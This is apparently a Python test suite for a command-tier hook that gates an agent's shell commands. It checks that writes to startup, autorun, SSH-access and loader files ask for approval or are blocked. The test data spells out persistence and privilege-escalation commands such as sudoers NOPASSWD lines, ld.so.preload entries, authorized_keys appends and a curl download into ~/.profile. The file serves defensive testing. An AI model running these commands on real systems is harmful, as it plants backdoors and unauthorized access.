"""Startup-file and autorun protection (policy 1.6.0): files and commands that make code run later, outside the session."""
import json
import os
import re
import sys
import unittest

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(ROOT, "hooks"))
import pretooluse_tiers as h  # noqa: E402

POL = h.load_policy()
NEW_PATH_RULES = {"B-ssh-access": 3, "B-loader-and-auth": 3, "P-python-site": 2, "P-shell-startup": 2, "P-autostart": 2,
                  "P-system-autorun": 2, "P-ssh-config": 2, "P-devtool-autorun": 2, "P-ssh-access-anywhere": 2}


def tier(cmd, windows=False):
    return h.classify_detail(cmd, POL, windows=windows)


def ids(cmd, windows=False):
    return [rid for _, rid in tier(cmd, windows)[1]]


class Policy(unittest.TestCase):
    def test_the_rules_exist_with_the_kind_that_gives_their_tier(self):
        raw = json.load(open(os.path.join(ROOT, "policy", "command-tiers.json"), encoding="utf-8"))
        kinds = {r["id"]: r["kind"] for r in raw["path_rules"]}
        for rid, t in NEW_PATH_RULES.items():
            with self.subTest(rid=rid):
                self.assertEqual(kinds[rid], "blocked" if t == 3 else "protected")
        self.assertIn(raw["version"], ("1.6.0", "1.7.0", "1.8.0", "1.9.0", "1.10.0", "1.11.0"))
        self.assertIn("T2-persistence-commands", [r["id"] for r in raw["rules"]])

    def test_the_policy_still_passes_the_strict_loader(self):
        self.assertTrue(h.load_policy(os.path.join(ROOT, "policy", "command-tiers.json")))

    def test_every_new_rule_is_hit_by_a_corpus_case(self):
        hit = set()
        with open(os.path.join(ROOT, "tests", "corpus", "bypass_cases.jsonl"), encoding="utf-8") as f:
            for line in f:
                if line.strip():
                    c = json.loads(line)
                    if c["category"] == "startup-files":
                        hit.update(ids(c["command"], c.get("tool") == "PowerShell"))
        self.assertEqual(sorted(set(NEW_PATH_RULES) - hit), [])


class Writes(unittest.TestCase):
    def test_a_startup_file_write_asks_in_every_spelling(self):
        for cmd in ("echo x >> ~/.bashrc", 'echo x >>"$HOME/.zshrc"', "echo x >> ${HOME}/.profile", "tee -a ~/.bashrc <<< x",
                    "sed -i 's/a/b/' ~/.bashrc", "cp rc ~/.zshrc", "cd ~ && echo x >> .bashrc", "echo x >> ~/.BASHRC", "mv ~/.bashrc ~/.bashrc.old",
                    "sh -c 'echo x >> ~/.bashrc'", "echo x >> ~/.{bashrc,zshrc}", "echo x >> ~/.config/fish/config.fish", "ln -sf evil ~/.bashrc",
                    "curl -o ~/.profile http://example.invalid/x", "cat > ~/.bashrc <<'EOF'\nalias a=b\nEOF", "rm ~/.bashrc"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 2, tier(cmd)[1])
                self.assertIn("P-shell-startup", ids(cmd))

    def test_reading_a_startup_file_stays_free(self):
        for cmd in ("cat ~/.bashrc", "grep PATH ~/.zshrc", "head ~/.profile", "ls ~/.config/autostart", "rg bashrc src"):
            with self.subTest(cmd=cmd):
                self.assertLessEqual(tier(cmd)[0], 1)

    def test_remote_access_and_loader_files_are_blocked(self):
        for cmd in ("echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys", "cat k.pub >> /home/bob/.ssh/authorized_keys", "echo >>~/.ssh/authorized_keys",
                    "echo c > ~/.ssh/rc", "echo /tmp/x.so > /etc/ld.so.preload", "echo 'bob ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
                    "tee /etc/sudoers.d/bob <<< x", "echo x > /etc/pam.d/sshd", "echo x > /etc/ld.so.conf.d/x.conf",
                    "echo /etc/doas.conf > /etc/doas.conf"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 3, tier(cmd)[1])

    def test_a_fixture_or_variable_path_to_authorized_keys_asks_but_does_not_block(self):
        for cmd in ("echo k >> tests/fixtures/.ssh/authorized_keys", "echo k >> $SSHDIR/authorized_keys", "cd $HOME/.ssh && echo k >> authorized_keys"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 2, tier(cmd)[1])
        self.assertEqual(tier("echo k >> $env:ProgramData\\ssh\\administrators_authorized_keys", windows=True)[0], 3)

    def test_python_site_hooks_ask(self):
        for cmd in ("echo import os > /usr/lib/python3/site-packages/x.pth", "cp s.py .venv/lib/python3.12/site-packages/sitecustomize.py",
                    "rm .venv/lib/python3.12/site-packages/x.pth"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 2, tier(cmd)[1])
                self.assertIn("P-python-site", ids(cmd))

    def test_jobs_that_start_at_login_or_boot_ask(self):
        for cmd in ("cp x.service ~/.config/systemd/user/x.service", "cp x.desktop ~/.config/autostart/x.desktop", "cp a.plist ~/Library/LaunchAgents/a.plist",
                    "echo '* * * * * x' > /etc/cron.d/x", "tee /etc/systemd/system/x.service < u", "echo x > /etc/profile.d/x.sh", "echo x >> /etc/environment",
                    "echo x > /var/spool/cron/crontabs/bob", "echo x > /tmp/../etc/profile.d/a.sh", "cd /etc/cron.d && echo x > job"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 2, tier(cmd)[1])

    def test_ssh_config_and_devtool_autorun_files_ask(self):
        for cmd in ("echo 'Host *' >> ~/.ssh/config", "echo '{}' > .vscode/tasks.json", "echo x > .devcontainer/devcontainer.json", "echo 'export X=1' > .envrc"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 2, tier(cmd)[1])

    def test_names_that_only_look_like_startup_files_are_not_matched(self):
        for cmd in ("echo hi > docs/profile.md", "echo x > startup.md", "touch src/bashrc.txt", "echo x > profile.ps1.md", "echo x > notes/etc/cron.d/x",
                    "echo x > rootfs/etc/profile.d/x.sh", "echo x > docs/.ssh/config.md", "echo x > my-site-packages/a.pth",
                    "git commit -m 'update .bashrc docs'", "echo '.bashrc' >> .gitignore", "echo x > conftest.py"):
            with self.subTest(cmd=cmd):
                self.assertLessEqual(tier(cmd)[0], 1, tier(cmd)[1])

    def test_a_known_over_ask_is_documented_not_hidden(self):
        # copying a protected file out asks too (as `cp CLAUDE.md /tmp/x` already did); the rule matches every path argument
        self.assertEqual(tier("cp ~/.bashrc backup/bashrc.bak")[0], 2)


class PowerShellAndWindows(unittest.TestCase):
    def test_profile_variable_and_paths_ask(self):
        for cmd in ("Add-Content $PROFILE 'x'", "Add-Content -Path $PROFILE.CurrentUserAllHosts -Value x", "Set-Content -Path $profile -Value x",
                    "Out-File -FilePath $PROFILE -Append", "New-Item -Path $PROFILE -Force",
                    'Add-Content "$HOME\\Documents\\PowerShell\\Microsoft.PowerShell_profile.ps1" x',
                    "Add-Content C:\\Users\\Bob\\Documents\\WindowsPowerShell\\profile.ps1 x",
                    'copy x.bat "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.bat"',
                    'Copy-Item x.lnk "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"'):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd, windows=True)[0], 2, tier(cmd, windows=True)[1])

    def test_the_all_users_profile_and_scheduler_paths_ask_through_variables(self):
        for cmd in ('echo x >> "C:\\Program Files\\PowerShell\\7\\profile.ps1"', 'echo x >> "$env:SystemRoot\\System32\\Tasks\\a"',
                    'echo x >> "$env:SystemRoot\\System32\\GroupPolicy\\User\\Scripts\\Logon\\a.bat"'):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd, windows=True)[0], 2, tier(cmd, windows=True)[1])

    def test_the_all_users_ssh_admin_key_file_is_blocked(self):
        self.assertEqual(tier("echo x > C:\\ProgramData\\ssh\\administrators_authorized_keys", windows=True)[0], 3)

    def test_reading_the_profile_does_not_block(self):
        for cmd in ("Get-Content $PROFILE", "type $PROFILE", "Get-ScheduledTask", "schtasks /query"):
            with self.subTest(cmd=cmd):
                self.assertLess(tier(cmd, windows=True)[0], 3)


class Commands(unittest.TestCase):
    def test_commands_that_install_something_to_run_later_ask_with_a_reason(self):
        for cmd in ("crontab -e", "crontab mycron", "(crontab -l; echo '* * * * * x') | crontab -", "systemctl enable foo", "systemctl --user enable foo",
                    "launchctl load ~/Library/LaunchAgents/a.plist", "schtasks /create /tn x /tr y /sc daily", "direnv allow", "pre-commit install",
                    "conda init bash", "at now + 1 minute", "ssh-copy-id host", "chsh -s /bin/zsh"):
            with self.subTest(cmd=cmd):
                self.assertEqual(tier(cmd)[0], 2)
                self.assertIn("T2-persistence-commands", ids(cmd))

    def test_the_read_forms_are_not_named_as_persistence(self):
        for cmd in ("crontab -l", "systemctl status foo", "atq", "schtasks /query", "systemctl is-enabled foo", "at -l", "crontab -l -u bob"):
            with self.subTest(cmd=cmd):
                self.assertNotIn("T2-persistence-commands", ids(cmd))
                self.assertLessEqual(tier(cmd)[0], 2, "ask by default for an unknown command, never a block")

    def test_the_pattern_is_anchored_to_the_command_word(self):
        for cmd in ("echo crontab -e", "git commit -m 'systemctl enable x'", "grep 'chsh -s' README.md"):
            with self.subTest(cmd=cmd):
                self.assertNotIn("T2-persistence-commands", ids(cmd))


# One path per top-level alternative of every new rule: (rule id, command, windows). The mutation test below deletes each alternative in turn and
# requires that some case here stops naming the rule, so an alternative that no case reaches cannot hide.
ALTERNATIVES = [
    ("B-ssh-access", "echo k >> /home/bob/.ssh/authorized_keys", False), ("B-ssh-access", "echo k >> ~/.ssh/authorized_principals", False),
    ("B-ssh-access", "echo c > ~/.ssh/rc", False), ("B-ssh-access", "echo e > ~/.ssh/environment", False),
    ("B-ssh-access", "echo k >> C:/ProgramData/ssh/administrators_authorized_keys", False),
    ("B-loader-and-auth", "echo x > /etc/ld.so.preload", False), ("B-loader-and-auth", "echo x > /etc/ld.so.conf.d/a.conf", False),
    ("B-loader-and-auth", "echo x > /etc/sudoers.d/a", False), ("B-loader-and-auth", "echo x > /etc/doas.conf", False), ("B-loader-and-auth", "echo x > /etc/pam.d/sshd", False),
    ("B-loader-and-auth", "echo x > /etc/pam.conf", False), ("B-loader-and-auth", "echo x > /usr/local/etc/doas.conf", False),
    ("P-python-site", "echo x > a/site-packages/x.pth", False), ("P-python-site", "echo x > a/dist-packages/sitecustomize.py", False),
    ("P-python-site", "echo x > a/site-packages/usercustomize.py", False),
    ("P-shell-startup", "echo x >> ~/.bashrc", False), ("P-shell-startup", "echo x >> ~/.config/fish/conf.d/a.fish", False),
    ("P-shell-startup", "echo x >> ~/.config/environment.d/a.conf", False), ("P-shell-startup", "echo x >> $PROFILE", False),
    ("P-shell-startup", "echo x >> a/profile.ps1", False), ("P-shell-startup", "echo x >> a/Microsoft.VSCode_profile.ps1", False),
    ("P-autostart", "echo x > ~/.config/autostart/a.desktop", False), ("P-autostart", "echo x > ~/.config/systemd/user/a.service", False),
    ("P-autostart", "echo x > ~/Library/LaunchAgents/a.plist", False), ("P-autostart", 'copy a.bat "C:\\Users\\b\\Start Menu\\Programs\\Startup\\a.bat"', True),
    ("P-autostart", "echo x > /c/Windows/System32/Tasks/a", False), ("P-autostart", "echo x > /c/Windows/System32/GroupPolicy/User/Scripts/a", False),
    ("P-autostart", "echo x > /c/Windows/Tasks/a", False),
    ("P-system-autorun", "echo x > /etc/cron.d/a", False), ("P-system-autorun", "echo x > /etc/rc.local", False), ("P-system-autorun", "echo x > /etc/rc.d/rc.local", False),
    ("P-system-autorun", "echo x > /etc/init.d/a", False), ("P-system-autorun", "echo x > /etc/profile", False), ("P-system-autorun", "echo x > /etc/bashrc", False),
    ("P-system-autorun", "echo x > /etc/environment", False), ("P-system-autorun", "echo x > /etc/systemd/system/a.service", False),
    ("P-system-autorun", "echo x > /etc/udev/rules.d/a.rules", False), ("P-system-autorun", "echo x > /etc/ssh/sshd_config", False),
    ("P-system-autorun", "echo x > /var/spool/cron/crontabs/a", False), ("P-system-autorun", "echo x > /usr/lib/systemd/system/a.service", False),
    ("P-system-autorun", "echo x > /usr/local/lib/systemd/system/a.service", False), ("P-system-autorun", "echo x > /run/systemd/system/a.service", False),
    ("P-system-autorun", "echo x > /private/etc/crontab", False),
    ("P-system-autorun", "echo x > /etc/polkit-1/rules.d/a.rules", False), ("P-system-autorun", "echo x > C:/ProgramData/ssh/sshd_config", False), ("P-system-autorun", "echo x > /etc/apt/apt.conf.d/a", False),
    ("P-shell-startup", "echo x > ~/.vim/vimrc", False), ("P-shell-startup", "echo x > ~/.config/nvim/init.vim", False),
    ("P-shell-startup", "echo x > ~/.emacs.d/init.el", False), ("P-shell-startup", "echo x > ~/_vimrc", False),
    ("P-ssh-config", "echo x >> ~/.ssh/config", False), ("P-ssh-config", "echo x >> /etc/ssh/ssh_config", False), ("P-ssh-config", "cp -r skel ~/.ssh", False),
    ("P-devtool-autorun", "echo x > .vscode/tasks.json", False), ("P-devtool-autorun", "echo x > .devcontainer/a/devcontainer.json", False),
    ("P-devtool-autorun", "echo x > .devcontainer.json", False), ("P-devtool-autorun", "echo x > .envrc", False), ("P-devtool-autorun", "echo x > .direnvrc", False),
    ("P-devtool-autorun", "echo x > ~/.config/direnv/a", False),
    ("P-ssh-access-anywhere", "echo k >> tests/fixtures/authorized_keys", False), ("P-ssh-access-anywhere", "echo k >> docs/.ssh/rc", False),
]


def split_top(pattern):
    parts, depth, cur, i = [], 0, "", 0
    while i < len(pattern):
        c = pattern[i]
        if c == "\\":
            cur += pattern[i:i + 2]; i += 2; continue
        if c == "[":
            j = pattern.index("]", i + 2); cur += pattern[i:j + 1]; i = j + 1; continue
        depth += c == "("
        depth -= c == ")"
        if c == "|" and depth == 0:
            parts.append(cur); cur = ""
        else:
            cur += c
        i += 1
    return parts + [cur]


class EveryAlternativeIsPinned(unittest.TestCase):
    def test_each_case_names_its_rule_and_the_right_tier(self):
        for rid, cmd, win in ALTERNATIVES:
            with self.subTest(cmd=cmd):
                t, why = tier(cmd, win)
                self.assertIn(rid, ids(cmd, win))
                self.assertEqual(t, NEW_PATH_RULES[rid])

    def test_deleting_any_alternative_changes_some_case(self):
        import copy
        import tempfile
        path = os.path.join(ROOT, "policy", "command-tiers.json")
        raw = json.load(open(path, encoding="utf-8"))
        with tempfile.TemporaryDirectory() as d:
            for rid in NEW_PATH_RULES:
                rule = next(r for r in raw["path_rules"] if r["id"] == rid)
                alts = split_top(rule["pattern"])
                cases = [(c, w) for r, c, w in ALTERNATIVES if r == rid]
                for k, alt in enumerate(alts):
                    with self.subTest(rule=rid, alternative=alt):
                        mutated = copy.deepcopy(raw)
                        m = next(r for r in mutated["path_rules"] if r["id"] == rid)
                        rest = [a for j, a in enumerate(alts) if j != k]
                        m["pattern"] = "|".join(rest) if rest else "(?!)"
                        f = os.path.join(d, "p.json")
                        json.dump(mutated, open(f, "w", encoding="utf-8"))
                        pol2 = h.load_policy(f)
                        changed = [c for c, w in cases if rid not in [x for _, x in h.classify_detail(c, pol2, windows=w)[1]]]
                        self.assertTrue(changed, "no case in ALTERNATIVES reaches this alternative")


class Docs(unittest.TestCase):
    def test_the_new_rules_are_named_in_the_policy_readme_and_changelog(self):
        readme = open(os.path.join(ROOT, "policy", "README.md"), encoding="utf-8").read()
        change = open(os.path.join(ROOT, "CHANGELOG.md"), encoding="utf-8").read()
        for rid in NEW_PATH_RULES:
            with self.subTest(rid=rid):
                self.assertIn(rid, readme)
                self.assertIn(rid, change)
        self.assertRegex(change, r"(?m)^## \[0\.9\.0\] - \d{4}-\d{2}-\d{2}$")


if __name__ == "__main__":
    unittest.main()
